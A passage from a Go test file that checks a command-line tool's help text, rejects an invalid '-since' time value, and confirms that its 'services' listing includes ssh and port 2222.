		if !strings.Contains(out, c.name) {
			t.Errorf("help does not mention %s", c.name)
		}
	}
	if _, err := call(t, "report", "-state", t.TempDir(), "-since", "teatime"); err == nil {
		t.Error("a nonsense time was taken")
	}
	out, _ = call(t, "services")
	names := strings.Fields(out)
	if !slices.Contains(names, "ssh") || !slices.Contains(names, "2222") && !strings.Contains(out, "22, 2222") {
		t.Errorf("services: %s", out)
	}
}
